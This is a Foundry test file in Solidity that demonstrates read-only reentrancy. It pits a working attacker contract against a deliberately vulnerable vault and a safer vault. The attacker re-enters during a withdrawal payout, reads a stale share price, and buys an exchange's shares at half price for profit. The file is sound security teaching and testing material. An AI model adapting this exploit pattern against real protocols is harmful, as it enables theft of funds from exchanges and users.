// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {
    ReadOnlyVulnerableVault,
    ReadOnlySaferVault,
    ShareExchange,
    IShareVault,
    ShareVaultBase
} from "../src/ReadOnlyReentrancy.sol";

interface IVault is IShareVault {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
    function shares(address account) external view returns (uint256);
}

/// @dev Withdraws from the vault, and during the payout buys the exchange's
///      whole share inventory at whatever price the vault reports. Then it
///      redeems those shares once the vault's state is back to normal.
contract ReadOnlyAttacker {
    IVault public immutable vault;
    ShareExchange public immutable exchange;
    uint256 public priceSeenDuringPayout;
    bool private bought;

    constructor(IVault vault_, ShareExchange exchange_) {
        vault = vault_;
        exchange = exchange_;
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw(vault.shares(address(this)));

        // Redeem the shares bought during the payout.
        uint256 boughtShares = vault.shares(address(this));
        if (boughtShares > 0) vault.withdraw(boughtShares);
    }

    receive() external payable {
        if (bought) return;
        bought = true;

        uint256 price = vault.pricePerShare();
        priceSeenDuringPayout = price;

        uint256 inventory = vault.shares(address(exchange));
        exchange.buyShares{value: inventory * price / 1e18}(inventory);
    }
}

contract ReadOnlyReentrancyTest is Test {
    function setUp() public {
        vm.deal(address(this), 100 ether);
    }

    /// @dev Deploys the exchange and gives it 10 ETH worth of vault shares.
    function _stockExchange(IVault vault) internal returns (ShareExchange exchange) {
        exchange = new ShareExchange(vault);
        vault.deposit{value: 10 ether}();
        vault.transferShares(address(exchange), vault.shares(address(this)));
    }

    function testStalePriceLetsAttackerBuyHalfPrice() public {
        IVault vault = IVault(address(new ReadOnlyVulnerableVault()));
        ShareExchange exchange = _stockExchange(vault);

        ReadOnlyAttacker attacker = new ReadOnlyAttacker(vault, exchange);
        attacker.attack{value: 10 ether}();

        // Mid-payout the vault held 10 ETH but still counted 20 shares.
        assertEq(attacker.priceSeenDuringPayout(), 0.5e18, "price should read half");
        // Paid 10 ETH in, paid 5 ETH for shares, got 10 + 10 ETH out.
        assertEq(address(attacker).balance, 15 ether, "attacker profit");
        // The exchange sold 10 ETH of shares for 5 ETH.
        assertEq(address(exchange).balance, 5 ether, "exchange paid");
        assertEq(vault.shares(address(exchange)), 0, "exchange inventory gone");
        assertEq(vault.pricePerShare(), 1e18, "price looks normal afterwards");
    }

    function testConsistentStateKeepsPriceCorrect() public {
        IVault vault = IVault(address(new ReadOnlySaferVault()));
        ShareExchange exchange = _stockExchange(vault);

        ReadOnlyAttacker attacker = new ReadOnlyAttacker(vault, exchange);
        attacker.attack{value: 10 ether}();

        assertEq(attacker.priceSeenDuringPayout(), 1e18, "price should stay correct");
        // The attacker bought at the fair price and redeemed at the same price.
        assertEq(address(attacker).balance, 10 ether, "no profit");
        assertEq(address(exchange).balance, 10 ether, "exchange paid in full");
    }

    function testSaferVaultRoundTrip() public {
        ReadOnlySaferVault vault = new ReadOnlySaferVault();
        vault.deposit{value: 3 ether}();
        assertEq(vault.shares(address(this)), 3 ether);

        uint256 before = address(this).balance;
        vault.withdraw(3 ether);

        assertEq(address(this).balance - before, 3 ether);
        assertEq(vault.totalShares(), 0);
    }

    function testSaferVaultRejectsOverWithdraw() public {
        ReadOnlySaferVault vault = new ReadOnlySaferVault();
        vault.deposit{value: 1 ether}();

        vm.expectRevert(ShareVaultBase.InsufficientShares.selector);
        vault.withdraw(2 ether);
    }

    function testExchangeRejectsWrongPayment() public {
        IVault vault = IVault(address(new ReadOnlySaferVault()));
        ShareExchange exchange = _stockExchange(vault);

        vm.expectRevert(ShareExchange.WrongPayment.selector);
        exchange.buyShares{value: 1 ether}(2 ether);
    }

    receive() external payable {}
}
